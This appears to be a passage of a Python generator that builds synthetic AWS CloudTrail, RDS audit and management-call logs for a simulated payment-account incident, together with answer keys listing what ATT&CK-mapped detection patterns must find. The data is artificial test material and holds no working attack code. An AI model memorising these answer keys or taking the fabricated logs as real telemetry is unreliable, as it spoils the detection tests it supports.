    in_window = lambda e: EVENTS_WINDOW[0] <= e["metadata"]["event_timestamp"] <= EVENTS_WINDOW[1]
    ana = f"arn:aws:iam::{scopes['pagamentos-prod']['ref']}:user/ana.exemplo"
    checkout = resources[("pagamentos-prod", "api-checkout")]
    of = lambda test: [e["metadata"]["id"] for e in sorted(events, key=lambda e: e["metadata"]["event_timestamp"])
                       if in_window(e) and test(e)]
    return {"window": list(EVENTS_WINDOW),
            "resource": {"id": checkout, "ids": of(lambda e: e["principal"].get("asset_id") == checkout),
                         "process": "EVT-SYNT-0001"},
            "identity": {"id": ana, "credential": "AKIASYNTEXEMPLO00001",
                         "ids": of(lambda e: (e["principal"].get("user") or {}).get("userid") == ana),
                         "new_ip": NEW_IP, "new_ip_event": "EVT-SYNT-0004"},
            "traps": ["EVT-SYNT-0006", "EVT-SYNT-0007", "EVT-SYNT-0008"]}


# Data access logs (openspec/changes/data-access-logs): S3 data events from CloudTrail and the audit of the
# RDS database, only in Elasticsearch. In the night of the alert, api-checkout-role (the exposed workload)
# reads many objects of the card receipts bucket and worker-conciliacao-role deletes objects and rows. A
# routine reader works days before, outside the one-day window; one read comes from a role the graph does
# not know (pending); one read comes after the alert time.
S3_ACTION = {"read": "GetObject", "write": "PutObject", "delete": "DeleteObject", "list": "ListObjects"}
DB_STATEMENT = {"read": "SELECT", "write": "UPDATE", "delete": "DELETE"}
UNKNOWN_ROLE = "relatorios-legado-role"


def data_access_records(scopes, resources, identities):
    account = scopes["pagamentos-prod"]["ref"]
    bucket = resources[("pagamentos-prod", "comprovantes-pagamentos")].rsplit(":", 1)[1]
    role = lambda workload: f"{workload}-role"
    t = lambda base, seconds: iso(datetime.fromisoformat(base.replace("Z", "+00:00")) + timedelta(seconds=seconds))
    plan = []  # (time, role name, operation, source ip, user agent, object or table)
    for n in range(40):
        plan.append((t("2026-11-20T03:00:00Z", 15 * n), role("api-checkout"), "read", "10.20.3.17",
                     "aws-sdk-go/1.44", f"2026/11/comprovante-{n:04d}.pdf"))
    for n in range(60):
        plan.append((t("2026-11-20T03:05:00Z", 7 * n), role("worker-conciliacao"), "delete", "10.20.3.40",
                     "aws-sdk-java/2.20", f"2026/10/comprovante-{n:04d}.pdf"))
    for day in range(5, 0, -1):
        for n in range(2):
            plan.append((t("2026-11-14T09:00:00Z", 86400 * (5 - day) + 3600 * n), role("notifica-pagamento"), "read",
                         "10.20.3.55", "aws-sdk-python/1.34", f"2026/11/aviso-{day}{n}.pdf"))
    plan.append(("2026-11-20T03:07:30Z", UNKNOWN_ROLE, "read", "198.51.100.23", "aws-cli/2.15", "2026/11/comprovante-0007.pdf"))
    plan.append(("2026-11-20T03:30:00Z", role("api-checkout"), "read", "10.20.3.17", "aws-sdk-go/1.44",
                 "2026/11/comprovante-0099.pdf"))
    s3 = []
    for n, (when, who, operation, ip, agent, key) in enumerate(sorted(plan)):
        s3.append({"@timestamp": when, "event": {"id": f"ct-data-{n + 1:04d}", "action": S3_ACTION[operation],
                                                 "provider": "s3.amazonaws.com", "dataset": "aws.cloudtrail",
                                                 "outcome": "success"},
                   "aws": {"cloudtrail": {"user_identity": {"type": "AssumedRole",
                                                            "arn": f"arn:aws:sts::{account}:assumed-role/{who}/sessao-{n % 7}"},
                                          "resources": {"arn": f"arn:aws:s3:::{bucket}"}},
                           "s3": {"object": {"key": key}}},
                   "cloud": {"provider": "aws", "account": {"id": account}},
                   "source": {"ip": ip}, "user_agent": {"original": agent}, "synthetic": True})
    # A read without permission in the graph (observed-access-view): api-antifraude-role may only read
    # db-pagamentos. It gets a fixed ID after the numbering, so the IDs above do not shift.
    s3.append({"@timestamp": "2026-11-20T03:11:00Z", "event": {"id": "ct-data-0113", "action": S3_ACTION["read"],
                                                             "provider": "s3.amazonaws.com", "dataset": "aws.cloudtrail",
                                                             "outcome": "success"},
               "aws": {"cloudtrail": {"user_identity": {"type": "AssumedRole",
                                                        "arn": f"arn:aws:sts::{account}:assumed-role/{role('api-antifraude')}/sessao-9"},
                                      "resources": {"arn": f"arn:aws:s3:::{bucket}"}},
                       "s3": {"object": {"key": "2026/11/comprovante-0012.pdf"}}},
               "cloud": {"provider": "aws", "account": {"id": account}},
               "source": {"ip": "10.20.3.21"}, "user_agent": {"original": "aws-sdk-go/1.44"}, "synthetic": True})
    # Two denied reads (cloudtrail-denied-calls): attempts, not accesses. Fixed IDs after the numbering.
    for event_id, when, key in (("ct-data-0114", "2026-11-20T03:10:00Z", "2026/11/comprovante-0031.pdf"),
                                ("ct-data-0115", "2026-11-20T03:10:20Z", "2026/11/comprovante-0032.pdf")):
        s3.append({"@timestamp": when, "event": {"id": event_id, "action": S3_ACTION["read"],
                                                 "provider": "s3.amazonaws.com", "dataset": "aws.cloudtrail",
                                                 "outcome": "failure"},
                   "aws": {"cloudtrail": {"user_identity": {"type": "AssumedRole",
                                                            "arn": f"arn:aws:sts::{account}:assumed-role/{role('api-antifraude')}/sessao-9"},
                                          "resources": {"arn": f"arn:aws:s3:::{bucket}"}, "error_code": "AccessDenied"},
                           "s3": {"object": {"key": key}}},
                   "cloud": {"provider": "aws", "account": {"id": account}},
                   "source": {"ip": "10.20.3.21"}, "user_agent": {"original": "aws-sdk-go/1.44"}, "synthetic": True})
    database = [("2026-11-20T03:09:10Z", "orders", 1), ("2026-11-20T03:09:40Z", "payments", 2),
                ("2026-11-20T03:10:20Z", "receipts", 3)]
    audit = []
    for n, (when, table, _) in enumerate(database):
        audit.append({"@timestamp": when, "event": {"id": f"db-audit-{n + 1:04d}", "dataset": "aws.rds_audit",
                                                    "outcome": "success"},
                      "db": {"instance": "db-pagamentos", "user": {"name": role("worker-conciliacao")},
                             "statement": {"operation": DB_STATEMENT["delete"], "table": table}},
                      "cloud": {"provider": "aws", "account": {"id": account}},
                      "source": {"ip": "10.20.3.40"}, "synthetic": True})
    audit.append({"@timestamp": "2026-11-18T14:00:00Z", "event": {"id": "db-audit-0004", "dataset": "aws.rds_audit",
                                                                  "outcome": "success"},
                  "db": {"instance": "db-pagamentos", "user": {"name": role("api-antifraude")},
                         "statement": {"operation": DB_STATEMENT["read"], "table": "payments"}},
                  "cloud": {"provider": "aws", "account": {"id": account}},
                  "source": {"ip": "10.20.3.21"}, "synthetic": True})
    return {"cloudtrail_data": s3, "db_audit": audit}


def management_records(scopes, resources):
    """Management calls of the control plane (cloudtrail-management-events): ApiCall facts only, no edge."""
    account = scopes["pagamentos-prod"]["ref"]
    bucket = resources[("pagamentos-prod", "comprovantes-pagamentos")]
    session = lambda role, n: f"arn:aws:sts::{account}:assumed-role/{role}/sessao-{n}"
    user = f"arn:aws:iam::{account}:user/ana.exemplo"
    cross = f"arn:aws:iam::{account}:role/conciliacao-cross-role"
    plan = [  # (id, time, caller, action, service, target or None, error or None, source ip, user agent)
        ("ct-mgmt-0001", "2026-11-20T02:58:00Z", session("api-checkout-role", 1), "AssumeRole", "sts.amazonaws.com",
         cross, None, "10.20.3.17", "aws-sdk-go/1.44"),
        ("ct-mgmt-0002", "2026-11-20T02:40:00Z", user, "GetCallerIdentity", "sts.amazonaws.com",
         None, None, "203.0.113.50", "aws-cli/2.15"),
        ("ct-mgmt-0003", "2026-11-20T02:45:00Z", user, "CreateAccessKey", "iam.amazonaws.com",
         user, None, "203.0.113.50", "aws-cli/2.15"),
        ("ct-mgmt-0004", "2026-11-20T02:50:00Z", session("api-checkout-role", 1), "CreateAccessKey", "iam.amazonaws.com",
         user, "AccessDenied", "10.20.3.17", "aws-sdk-go/1.44"),
        ("ct-mgmt-0005", "2026-11-20T03:01:00Z", session("worker-conciliacao-role", 2), "PutBucketPolicy",
         "s3.amazonaws.com", bucket, None, "10.20.3.40", "aws-sdk-java/2.20"),
    ]
    out = []
    for event_id, when, caller, action, service, target, error, ip, agent in plan:
        trail = {"user_identity": {"arn": caller}}
        if target:
            trail["resources"] = {"arn": target}
        if error:
            trail["error_code"] = error
        out.append({"@timestamp": when, "event": {"id": event_id, "action": action, "provider": service,
                                                  "dataset": "aws.cloudtrail",
                                                  "outcome": "failure" if error else "success"},
                    "aws": {"cloudtrail": trail}, "cloud": {"provider": "aws", "account": {"id": account}},
                    "source": {"ip": ip}, "user_agent": {"original": agent}, "synthetic": True})
    return {"cloudtrail_management": out}


def expected_crown_jewel_suggestions(g, resources, risks, accesses):
    """The candidates and their signal kinds at the scenario time, from the generator's own plan
    (openspec/specs/crown-jewel-suggestions), with the thresholds of context/crown_jewel_suggestions.yaml
    repeated here. The business unit comes from the scope rows of the spreadsheet: the units reached only
    through the hierarchy (Plataforma, Corporativo, Analytics of the folder) have no high risk."""
    import unicodedata
    plain = lambda s: "".join(c for c in unicodedata.normalize("NFKD", s) if not unicodedata.combining(c)).lower()
    words = ("pagamento", "cartao", "card", "cliente", "customer", "pii", "folha", "payroll", "backup", "secret")
    unit_of_scope = {scope: bu_id(unit) for kind, scope, _, unit, _, _ in SPREADSHEET if kind == "scope"}
    risky = {t for r in risks if r["severity"] in ("high", "critical") for t in r["context"]["target"]["id"]}
    designated = {resources[t] for cj in CROWN_JEWELS.values() for t in cj["targets"]}
    in_force = lambda e: e["props"]["since"] <= SCENARIO_TIME and (e["props"]["until"] is None
                                                                   or e["props"]["until"] > SCENARIO_TIME)
    window = iso(datetime.fromisoformat(SCENARIO_TIME.replace("Z", "+00:00")) - timedelta(days=30))
    out = []
    for (scope, name), rid in resources.items():
        if g.nodes[rid]["type"] not in ("Database", "Bucket") or rid in designated:
            continue
        kinds = []
        if CLASSIFICATION.get((scope, name)) in ("restricted", "confidential", "pii"):
            kinds.append("classification")
        if rid in risky or unit_of_scope.get(scope) in risky:
            kinds.append("business_risk")
        writers = {e["from"] for e in g.edges if e["relationship"] == "ACCESSES" and e["to"] == rid
                   and e["props"].get("level") == "write" and in_force(e)}
        if len(writers) >= 2:
            kinds.append("writers")
        seen = [a for a in accesses if a["target"] == rid and window <= a["at"] <= SCENARIO_TIME]
        done = {a["actor"] for a in seen if a["outcome"] != "failure" and a["actor"]}
        if len(done) >= 3 or any(a["outcome"] == "failure" for a in seen):
            kinds.append("observed_use")
        if any(w in plain(name) for w in words):
            kinds.append("name")
        if kinds:
            out.append({"id": rid, "name": name, "signals": kinds})
    return sorted(out, key=lambda c: (-len(c["signals"]), c["name"], c["id"]))


def expected_api_calls(raw):
    """Each management call as the load must store it: id, actor (the role of a session), target, action,
    outcome, error and time."""
    def identity(arn):
        if ":assumed-role/" in arn:
            account, role = arn.split("::")[1].split(":")[0], arn.split("/")[1]
            return f"arn:aws:iam::{account}:role/{role}"
        return arn
    out = [{"id": d["event"]["id"], "actor": identity(d["aws"]["cloudtrail"]["user_identity"]["arn"]),
            "target": d["aws"]["cloudtrail"].get("resources", {}).get("arn"), "action": d["event"]["action"],
            "outcome": d["event"]["outcome"], "error": d["aws"]["cloudtrail"].get("error_code"),
            "at": d["@timestamp"]} for d in raw["cloudtrail_management"]]
    return sorted(out, key=lambda c: c["id"])


def expected_data_access(scopes, resources, raw):
    """Each access as the load must store it, from the generator's own plan: id, target, actor (None
    for the unknown role), operation and time."""
    account = scopes["pagamentos-prod"]["ref"]
    role_id = lambda name: f"arn:aws:iam::{account}:role/{name}"
    known = {role_id(n) for n in ("api-checkout-role", "worker-conciliacao-role", "notifica-pagamento-role",
                                  "api-antifraude-role")}
    operation = {**{v: k for k, v in S3_ACTION.items()}, **{v: k for k, v in DB_STATEMENT.items()}}
    out = []
    for d in raw["cloudtrail_data"]:
        who = role_id(d["aws"]["cloudtrail"]["user_identity"]["arn"].split("/")[1])
        out.append({"id": d["event"]["id"], "target": d["aws"]["cloudtrail"]["resources"]["arn"],
                    "actor": who if who in known else None, "operation": operation[d["event"]["action"]],
                    "outcome": d["event"]["outcome"], "at": d["@timestamp"]})
    for d in raw["db_audit"]:
        out.append({"id": d["event"]["id"], "target": resources[("pagamentos-prod", d["db"]["instance"])],
                    "actor": role_id(d["db"]["user"]["name"]), "operation": operation[d["db"]["statement"]["operation"]],
                    "outcome": d["event"]["outcome"], "at": d["@timestamp"]})
    return {"accesses": sorted(out, key=lambda a: a["id"]), "unknown_role": UNKNOWN_ROLE}


def expected_techniques(g, scopes, resources, identities, images, repos, findings, incidents, records, accesses=(),
                        calls=()):
    """What the technique patterns (T1190, T1048, T1552.001, T1530, T1021, T1078, T1199, T1552.005, T1485) must find at the scenario time
    (openspec/changes/archive/2026-12-02-attack-covered-patterns), walked over the generator's own edges and flow plan, not by the
    code under test. Business unit and owner are left to the cases: they come from the cascade of the load."""
    at = SCENARIO_TIME
    window = iso(datetime.fromisoformat(at.replace("Z", "+00:00")) - timedelta(days=1))  # observed_within: P1D
    in_force = lambda e: e["props"]["since"] <= at and (e["props"]["until"] is None or e["props"]["until"] > at)
    edges = [e for e in g.edges if in_force(e)] + [
        {"from": resources[k], "relationship": "USES_IDENTITY", "to": v} for k, v in identities.items() if k in resources]
    edges += [{"from": f"crown-jewel:{cid}", "relationship": "DESIGNATES", "to": resources[t]}
              for cid, c in CROWN_JEWELS.items() for t in c["targets"]]
    # CONNECTS_TO as the flow load builds it: holder of each side at the start of the flow, one edge per
    # source, destination, port and protocol, from the first start to the last end.
    connections = {}
    for r in records:
        src = holder_at(g, f"{r['network']}/{r['src_ip']}", r["start"])
        dst = holder_at(g, f"{r['network']}/{r['dst_ip']}", r["start"]) or (
            None if r["dst_ip"].startswith("10.") else f"external:{r['dst_ip']}")
        if src and dst:
            c = connections.setdefault((src, dst, r["dst_port"]), {"since": r["start"], "until": r["end"]})
            c["since"], c["until"] = min(c["since"], r["start"]), max(c["until"], r["end"])
    seen = [(s, d) for (s, d, _), c in connections.items() if c["since"] <= at and c["until"] > window]
    # Data accesses in the one-day window that ends at the alert time (within: P1D), by target or by actor.
    in_window = [a for a in accesses if window <= a["at"] <= at]
    touching = lambda ids: sorted(a["id"] for a in in_window if a["target"] in ids)
    performed_by = lambda ids: sorted(a["id"] for a in in_window if a["actor"] in ids)
    # Management calls in the same window (cloudtrail-management-events), by caller or by target.
    calls_in_window = [c for c in calls if window <= c["at"] <= at]
    called_by = lambda ids: sorted(c["id"] for c in calls_in_window if c["actor"] in ids)
    acted_on = lambda ids: sorted(c["id"] for c in calls_in_window if c["target"] in ids)
    kind = lambda i: g.nodes[i]["type"] if i in g.nodes else "ExternalEndpoint"

    out = lambda rel, ids: sorted({e["to"] for e in edges if e["relationship"] == rel and e["from"] in ids})
    into = lambda rel, ids: sorted({e["from"] for e in edges if e["relationship"] == rel and e["to"] in ids})

    def walk(rel, ids, reverse=False):  # up to max_depth 3, without the starting ids
        found, frontier = set(), set(ids)
        for _ in range(3):
            frontier = set((into if reverse else out)(rel, frontier)) - found - set(ids)
            found |= frontier
        return sorted(found)

    open_findings = lambda targets: sorted(f["context"]["id"] for f in findings if f["context"]["state"] == "open"
                                           and f["context"]["target"]["id"] in targets)
    incidents_of = lambda targets: sorted(i["context"]["id"] for i in incidents
                                          if set(i["context"]["target"]["id"]) & set(targets))
    flows_of = lambda ids: sorted(r["flow_id"] for r in records
                                  if holder_at(g, f"{r['network']}/{r['src_ip']}", r["start"]) in ids)

    def reach_of(identity_ids):
        assumed = walk("CAN_ASSUME", identity_ids)
        reach = out("ACCESSES", set(identity_ids) | set(assumed))
        return {"assumable_identities": assumed, "reach": reach, "crown_jewels": into("DESIGNATES", reach)}

    def exploit(key):
        compute = resources[key]
        entry = into("ROUTES_TO", [compute])
        image, identity = out("RUNS_IMAGE", [compute]), out("USES_IDENTITY", [compute])
        hops = {"scope": out("LOCATED_IN", [compute]), "entry_point": entry,
                "entry_exposure": into("EXPOSES", entry), "direct_exposure": into("EXPOSES", [compute]),
                "image": image, "repository": out("BUILT_FROM", image), "identity": identity, **reach_of(identity)}
        return {"start": compute, "scope_hint": key[0], "hops": hops,
                "facts": {"resource_findings": open_findings([compute]), "image_findings": open_findings(image),
                          "repository_findings": open_findings(hops["repository"]),
                          "previous_incidents": incidents_of([compute]), "reach_findings": open_findings(hops["reach"])}}

    source = holder_at(g, f"vpc-pagamentos-prod/{SCENARIO_IP}", at)
    identity = out("USES_IDENTITY", [source])
    exfiltration = {"start": f"vpc-pagamentos-prod/{SCENARIO_IP}", "value": SCENARIO_IP, "network": "vpc-pagamentos-prod",
                    "hops": {"resource": [source], "scope": out("LOCATED_IN", [source]),
                             "destinations": sorted({d for s, d in seen if s == source and kind(d) == "ExternalEndpoint"}),
                             "identity": identity, **reach_of(identity)}}
    exfiltration["facts"] = {"flows": flows_of([source]), "previous_incidents": incidents_of([source]),
                             "reach_findings": open_findings(exfiltration["hops"]["reach"])}

    repository = repos["api-checkout"]
    image = into("BUILT_FROM", [repository])
    running = into("RUNS_IMAGE", image)
    identity = out("USES_IDENTITY", running)
    secrets = {"start": repository, "value": "api-checkout",
               "hops": {"image": image, "resource": running, "scope": out("LOCATED_IN", running), "identity": identity,
                        "credentials": into("AUTHENTICATES_AS", identity), **reach_of(identity)}}
    secrets["facts"] = {"repository_findings": open_findings([repository]), "image_findings": open_findings(image),
                        "resource_incidents": incidents_of(running),
                        "reach_findings": open_findings(secrets["hops"]["reach"])}

    def storage(key):
        target = resources[key]
        accessors = into("ACCESSES", [target])
        assumers = walk("CAN_ASSUME", accessors, reverse=True)
        users = into("USES_IDENTITY", set(accessors) | set(assumers))
        return {"start": target, "value": key[1],
                "hops": {"scope": out("LOCATED_IN", [target]), "direct_exposure": into("EXPOSES", [target]),
                         "crown_jewels": into("DESIGNATES", [target]), "accessors": accessors, "assumers": assumers,
                         "users": users, "credentials": into("AUTHENTICATES_AS", set(accessors) | set(assumers)),
                         "user_entry_point": into("ROUTES_TO", users), "user_exposure": into("EXPOSES", users)},
                "facts": {"target_findings": open_findings([target]), "target_incidents": incidents_of([target]),
                          "user_findings": open_findings(users), "data_access": touching([target])}}

    origin = resources[("pagamentos-prod", "api-checkout")]
    peers = sorted({d for s, d in seen if s == origin and kind(d) != "ExternalEndpoint"})
    peer_image, peer_identity = out("RUNS_IMAGE", peers), out("USES_IDENTITY", peers)
    peer_reach = out("ACCESSES", peer_identity)
    lateral = {"start": origin, "value": "api-checkout", "scope_hint": "pagamentos-prod",
               "hops": {"peers": peers, "peer_scope": out("LOCATED_IN", peers), "peer_image": peer_image,
                        "peer_repository": out("BUILT_FROM", peer_image), "peer_identity": peer_identity,
                        "peer_reach": peer_reach, "peer_crown_jewels": into("DESIGNATES", peer_reach)},
               "facts": {"flows": flows_of([origin]), "peer_findings": open_findings(peers),
                         "peer_image_findings": open_findings(peer_image),
                         "peer_repository_findings": open_findings(out("BUILT_FROM", peer_image)),
                         "peer_incidents": incidents_of(peers)}}

    # Second batch (openspec/changes/archive/2026-12-02-more-technique-patterns).
    def account(start):
        users = into("USES_IDENTITY", [start])
        assumed = walk("CAN_ASSUME", [start])
        reach = out("ACCESSES", {start} | set(assumed))
        credentials = into("AUTHENTICATES_AS", [start])
        return {"start": start, "hops": {
                    "scope": out("LOCATED_IN", [start]), "credentials": credentials, "users": users,
                    "user_entry_point": into("ROUTES_TO", users), "user_exposure": into("EXPOSES", users),
                    "assumers": walk("CAN_ASSUME", [start], reverse=True), "assumable_identities": assumed,
                    "reach": reach, "reach_scope": out("LOCATED_IN", reach), "crown_jewels": into("DESIGNATES", reach)},
                "facts": {"identity_incidents": incidents_of([start]), "credential_incidents": incidents_of(credentials),
                          "reach_findings": open_findings(reach), "identity_api_calls": called_by([start])}}

    def trust(start):
        assumers = walk("CAN_ASSUME", [start], reverse=True)
        assumer_users = into("USES_IDENTITY", assumers)
        reach = out("ACCESSES", [start])
        return {"start": start, "hops": {
                    "scope": out("LOCATED_IN", [start]), "assumers": assumers,
                    "assumer_scope": out("LOCATED_IN", assumers), "assumer_users": assumer_users,
                    "assumer_entry_point": into("ROUTES_TO", assumer_users),
                    "assumer_exposure": into("EXPOSES", assumer_users),
                    "reach": reach, "reach_scope": out("LOCATED_IN", reach), "crown_jewels": into("DESIGNATES", reach)},
                "facts": {"identity_incidents": incidents_of([start]), "assumer_incidents": incidents_of(assumers),
                          "reach_findings": open_findings(reach), "assumer_user_findings": open_findings(assumer_users),
                          "identity_api_calls": called_by([start]), "assumed_by": acted_on([start])}}

    def metadata(key):
        compute = resources[key]
        entry = into("ROUTES_TO", [compute])
        image, identity = out("RUNS_IMAGE", [compute]), out("USES_IDENTITY", [compute])
        repository = out("BUILT_FROM", image)
        assumed = walk("CAN_ASSUME", identity)
        reach = out("ACCESSES", set(identity) | set(assumed))
        return {"start": compute, "scope_hint": key[0], "hops": {
                    "scope": out("LOCATED_IN", [compute]), "entry_point": entry,
                    "entry_exposure": into("EXPOSES", entry), "direct_exposure": into("EXPOSES", [compute]),
                    "image": image, "repository": repository, "identity": identity,
                    "credentials": into("AUTHENTICATES_AS", identity), "assumable_identities": assumed,
                    "reach": reach, "reach_scope": out("LOCATED_IN", reach), "crown_jewels": into("DESIGNATES", reach)},
                "facts": {"resource_findings": open_findings([compute]), "image_findings": open_findings(image),
                          "repository_findings": open_findings(repository), "identity_incidents": incidents_of(identity),
                          "reach_findings": open_findings(reach)}}

    def destruction(start):
        assumed = walk("CAN_ASSUME", [start])
        data = sorted(r for r in out("ACCESSES", {start} | set(assumed)) if g.nodes[r]["type"] in ("Database", "Bucket"))
        return {"start": start, "hops": {
                    "scope": out("LOCATED_IN", [start]), "users": into("USES_IDENTITY", [start]),
                    "credentials": into("AUTHENTICATES_AS", [start]), "assumable_identities": assumed,
                    "data_reach": data, "data_scope": out("LOCATED_IN", data), "crown_jewels": into("DESIGNATES", data)},
                "facts": {"data_findings": open_findings(data), "data_incidents": incidents_of(data),
                          "identity_incidents": incidents_of([start]), "identity_activity": performed_by([start]),
                          "data_activity": touching(data)}}

    person = f"arn:aws:iam::{scopes['pagamentos-prod']['ref']}:user/ana.exemplo"
    batch2 = {"T1078": account(person),
              "T1078_workload": account(identities[("pagamentos-prod", "api-checkout")]),
              "T1199": trust(identity_id("aws", scopes["pagamentos-prod"]["ref"], "conciliacao-cross")),
              "T1552.005": metadata(("pagamentos-prod", "api-checkout")),
              "T1485": destruction(identities[("pagamentos-prod", "worker-conciliacao")])}

    return {**batch2, "T1190": exploit(("pagamentos-prod", "api-checkout")),
            "T1190_closed_entry": exploit(("pagamentos-dev", "api-checkout")),
            "T1190_direct": exploit(("pagamentos-prod", "bastion-pagamentos")),
            "T1048": exfiltration, "T1552.001": secrets,
            "T1530": storage(("pagamentos-prod", "comprovantes-pagamentos")),
            "T1530_past_incident": storage(("logistica-prod", "etiquetas-logistica")),
            "T1021": lateral}


def generate(dest):
    dest = Path(dest)
    dest.mkdir(parents=True, exist_ok=True)
    rng = random.Random(SEED)
    g, scopes, resources, identities, images, repos = build_graph(rng)
    findings, incidents, risks = build_facts(rng, g, scopes, resources, images, repos)
    answer_key = build_answer_key(g, scopes, resources, identities, images, repos, findings, incidents, risks)
    raw = raw_sources(rng, g, identities, resources, findings)
    raw["vpc_flow"] = flow_records(g, resources)
    raw.update(exposure_records(g, scopes, resources))
    # The configuration history and what the collector derives from it, cloud_exposure included.
    raw["aws_config_items"] = config_items(scopes, resources)
    raw.update(config_history.derive(raw["aws_config_items"],
                                     {e["ref"]: name for name, e in scopes.items() if e["ref"] and e["cloud"] == "aws"}))
    answer_key["configuration"] = expected_configuration(scopes, resources, raw)
    # The identity providers and what the collector derives from their captured states.
    raw["idp_config_items"] = idp_items(scopes)
    raw.update(idp_history.derive(raw["idp_config_items"]))
    answer_key["identity_provider"] = expected_identity_provider(scopes, raw)
    answer_key["flows"] = expected_flows(g, resources, raw["vpc_flow"])
    raw.update(data_access_records(scopes, resources, identities))
    answer_key["data_access"] = expected_data_access(scopes, resources, raw)
    raw.update(management_records(scopes, resources))
    answer_key["api_calls"] = expected_api_calls(raw)
    events = security_events(scopes, resources)
    answer_key["events"] = expected_events(scopes, resources, events)
    answer_key["crown_jewel_suggestions"] = expected_crown_jewel_suggestions(
        g, resources, risks, answer_key["data_access"]["accesses"])
    # The identity triage brings the calls of the identity in the day before the alert, as the techniques do.
    window = iso(datetime.fromisoformat(SCENARIO_TIME.replace("Z", "+00:00")) - timedelta(days=1))
    triage = answer_key["triages"]["identity"]
    triage["facts"]["identity_api_calls"] = sorted(
        c["id"] for c in answer_key["api_calls"] if c["actor"] == triage["start"] and window <= c["at"] <= SCENARIO_TIME)
    answer_key["techniques"] = expected_techniques(g, scopes, resources, identities, images, repos, findings, incidents,
                                                   raw["vpc_flow"], answer_key["data_access"]["accesses"],
                                                   answer_key["api_calls"])

    def write(name, content):
        (dest / name).write_text(
            json.dumps(content, ensure_ascii=False, indent=1, sort_keys=True) + "\n", encoding="utf-8")

    # The exposure comes through its sources (exposure_records) and the adapters, not through the graph file.
    exposure = {i for i, n in g.nodes.items() if n["type"] in EXPOSURE_TYPES}
    write("graph.json", {"nodes": sorted((n for i, n in g.nodes.items() if i not in exposure), key=lambda n: n["id"]),
                         "edges": [e for e in g.edges if e["relationship"] not in EXPOSURE_RELATIONSHIPS
                                   and e["from"] not in exposure and e["to"] not in exposure]})
    # The findings arrive through the raw sources and the adapters. The canonical format
    # stays only as an answer key, to check that the adapters rebuild it.
    write("findings_answer_key.json", findings)
    (dest / "raw").mkdir(exist_ok=True)
    for source, docs in raw.items():
        write(f"raw/{source}.json", docs)
    write("discovery_answer_key.json", discovery_answer_key())
    write("events.json", events)  # read by context/events.py; never loaded into the stores
    write("incidents.json", incidents)
    write("risks.json", risks)
    write("scenario.json", answer_key)
    with open(dest / "business_units.csv", "w", newline="", encoding="utf-8") as f:
        w = csv.writer(f, lineterminator="\n")
        w.writerow(["target_type", "scope", "name", "business_unit", "owner", "updated_at"])
        w.writerows(SPREADSHEET)
    return {"nodes": len(g.nodes), "edges": len(g.edges), "findings": len(findings),
            "raw_sources": len(raw),
            "incidents": len(incidents), "risks": len(risks), "spreadsheet_rows": len(SPREADSHEET)}


def main():
    p = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    p.add_argument("--dest", default="data/synthetic")
    args = p.parse_args()
    summary = generate(args.dest)
    print(f"generated in {args.dest}: " + ", ".join(f"{v} {k.replace('_', ' ')}" for k, v in summary.items()))


if __name__ == "__main__":
    main()
